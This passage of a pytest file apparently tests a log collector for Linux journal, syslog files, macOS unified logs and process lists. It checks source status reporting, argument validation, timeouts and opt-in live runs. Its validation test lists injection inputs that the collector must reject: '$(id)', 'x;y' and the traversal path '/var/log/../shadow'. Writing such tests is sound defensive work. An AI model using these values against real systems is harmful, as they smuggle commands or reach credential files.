                                   "Dec 20 18:30:00 web-01 sshd[2]: Failed password for root\n", encoding="utf-8")
    host = make_host(tmp_path, have=())
    result = _collect(shell, host, *_args("--source", "logs", "--file", str(logs / "auth.log"),
                                          "--file", str(logs / "missing.log"), "--file", str(logs)))
    assert [(s.name.split("/")[-1], s.status, s.count) for s in result.sources] == [
        ("auth.log", "ok", 1), ("missing.log", "not_found", 0), ("logs", "failed", 0)]
    assert result.syslog_rows[0]["ProcessID"] == 2


@needs_posix
@pytest.mark.skipif(hasattr(os, "geteuid") and os.geteuid() == 0, reason="root reads every file")
@shells
def test_collector_reports_unreadable_files(tmp_path, shell):
    secure = tmp_path / "secure"
    secure.write_text("x\n", encoding="utf-8")
    secure.chmod(0)
    host = make_host(tmp_path, have=())
    result = _collect(shell, host, *_args("--source", "syslog_files", "--file", str(secure)))
    assert result.sources[0].status == "access_denied"


@needs_posix
@shells
def test_collector_reports_each_source_problem(tmp_path, shell):
    host = make_host(tmp_path, journal=sample_journal(), uid=1000, groups="josef users", journal_exit="1")
    result = _collect(shell, host, *_args("--source", "journal", "--source", "processes"))
    assert [(s.name, s.status) for s in result.sources] == [("journal", "failed"), ("processes", "ok")]
    assert "exit status 1" in result.sources[0].message
    host = make_host(tmp_path / "b", journal=sample_journal(), uid=1000, groups="josef users")
    result = _collect(shell, host, *_args("--source", "journal"))
    assert result.sources[0].status == "limited" and len(result.syslog_rows) == 10
    host = make_host(tmp_path / "c", have=())
    result = _collect(shell, host, *_args("--source", "journal"))
    assert result.sources[0].status == "not_found"


@needs_posix
@shells
def test_collector_on_macos(tmp_path, shell):
    host = make_host(tmp_path, system="Darwin", unified=sample_unified())
    result = _collect(shell, host, *_args("--source", "logs", "--source", "processes", "--subsystem", "com.apple.TCC",
                                          "--subsystem", "com.openssh.sshd", "--process", "Google Chrome", "--info",
                                          system="macos"), expect="macos")
    assert [s.name for s in result.sources] == ["unified_log", "processes"]
    assert [r["SeverityLevel"] for r in result.syslog_rows] == ["notice", "err", "crit"]
    args = (host / "log.args").read_text(encoding="utf-8").splitlines()
    assert args == ["show", "--style", "ndjson", "--start", "2026-12-19 18:00:00+0000", "--info", "--predicate",
                    '(subsystem == "com.apple.TCC" OR subsystem == "com.openssh.sshd") AND (process == "Google Chrome")']


@needs_posix
@shells
@pytest.mark.parametrize("args, match", [
    (["--os", "linux", "--source", "journal"], "--start-utc is required"),
    (_args(), "at least one --source"),
    (_args("--source", "everything"), "Not a source"),
    (_args("--source", "unified_log"), "macOS source"),
    (_args("--source", "journal", start="2026-12-19 18:00"), "not a time"),
    (_args("--source", "journal", start="2027-01-01T00:00:00Z"), "in the future"),
    (_args("--source", "journal", "--max-entries", "100001"), "--max-entries"),
    (_args("--source", "journal", "--max-entries", "-1"), "--max-entries"),
    (_args("--source", "journal", "--unit", "x;y"), "Not a unit name"),
    (_args("--source", "journal", "--identifier", "$(id)"), "Not a syslog identifier"),
    (_args("--source", "journal", "--priority", "9"), "--priority"),
    (_args("--source", "syslog_files", "--file", "relative.log"), "Not a log file path"),
    (_args("--source", "syslog_files", "--file", "/var/log/../shadow"), "Not a log file path"),
    (_args("--source", "journal", "--identifier"), "needs a value"),
    (_args("--source", "journal", "--surprise", "x"), "Unknown option"),
])
def test_collector_checks_its_own_arguments(tmp_path, shell, args, match):
    run = _run(shell, make_host(tmp_path), *args)
    assert run.returncode == 2
    record = json.loads(run.stdout.decode("utf-8").strip())
    assert record["kind"] == "error" and record["code"] == "bad_request" and match in record["message"]


@needs_posix
@shells
def test_collector_refuses_the_wrong_system(tmp_path, shell):
    run = _run(shell, make_host(tmp_path, system="Darwin"), *_args("--source", "processes"))
    assert run.returncode == 1 and '"code":"unsupported"' in run.stdout.decode()


@needs_posix
@shells
def test_collector_output_is_one_record_per_line(tmp_path, shell):
    run = _run(shell, make_host(tmp_path, journal=sample_journal()), *_args("--source", "logs", "--source", "processes"))
    assert run.returncode == 0
    lines = run.stdout.decode("utf-8").splitlines()
    assert all(isinstance(json.loads(line), dict) for line in lines)
    assert json.loads(lines[0])["pid"] > 0 and json.loads(lines[-1]) == {"kind": "end", "sections": 5}


@needs_posix
def test_timeout_stops_the_collector_and_its_commands(tmp_path):
    host = make_host(tmp_path, journal=sample_journal(), journal_sleep="")
    began = time.monotonic()
    with pytest.raises(CollectTimeoutError, match="within 2 seconds"):
        _collect(SHELLS[0][1], host, *_args("--source", "journal"), timeout=2)
    assert time.monotonic() - began < 15


@needs_posix
def test_run_collector_cut_short(tmp_path):
    script = tmp_path / "short.sh"
    script.write_text("printf '%s\\n' '" + linux_output()[0] + "'\necho broke >&2\nexit 3\n", encoding="utf-8")
    with pytest.raises(CollectorOutputError, match=r"exit code 3\): broke"):
        cu.run_collector(["/bin/sh", str(script)], 30)


# ---------------------------------------------------------------------------------------------------------
# Real computers: only with CINDERTRACE_LINUX_LIVE=1 or CINDERTRACE_MACOS_LIVE=1 (the CI jobs set them)
# ---------------------------------------------------------------------------------------------------------

def _live(system: str) -> bool:
    platform = sys.platform.startswith("linux") if system == "linux" else sys.platform == "darwin"
    return platform and os.environ.get(f"CINDERTRACE_{system.upper()}_LIVE") == "1"


@pytest.mark.skipif(not _live("linux"), reason="reads this computer: Linux with CINDERTRACE_LINUX_LIVE=1 only")
def test_real_linux(tmp_path):
    with SqliteStore(tmp_path / "live.db") as store:
        result = cu.collect_linux(store, since="1h", max_entries=500, timeout=120)
        print(result.summary().splitlines()[-1])  # counts only
        assert result.complete and result.process_rows
        assert {s.name: s.status for s in result.sources}["processes"] == "ok"
        assert not [s for s in result.sources if s.status in ("failed",)]
        assert store.rows("DeviceProcessEvents")


@pytest.mark.skipif(not _live("macos"), reason="reads this computer: macOS with CINDERTRACE_MACOS_LIVE=1 only")
def test_real_macos(tmp_path):
    with SqliteStore(tmp_path / "live.db") as store:
        result = cu.collect_macos(store, since="5m", max_entries=500, timeout=300)
        print(result.summary().splitlines()[-1])  # counts only
        assert result.complete and result.process_rows
        assert {s.name: s.status for s in result.sources} == {"unified_log": "ok", "processes": "ok"}
        assert result.syslog_rows and all(r["TimeGenerated"] for r in result.syslog_rows)
        assert any(r["FolderPath"].startswith("/") for r in result.process_rows)
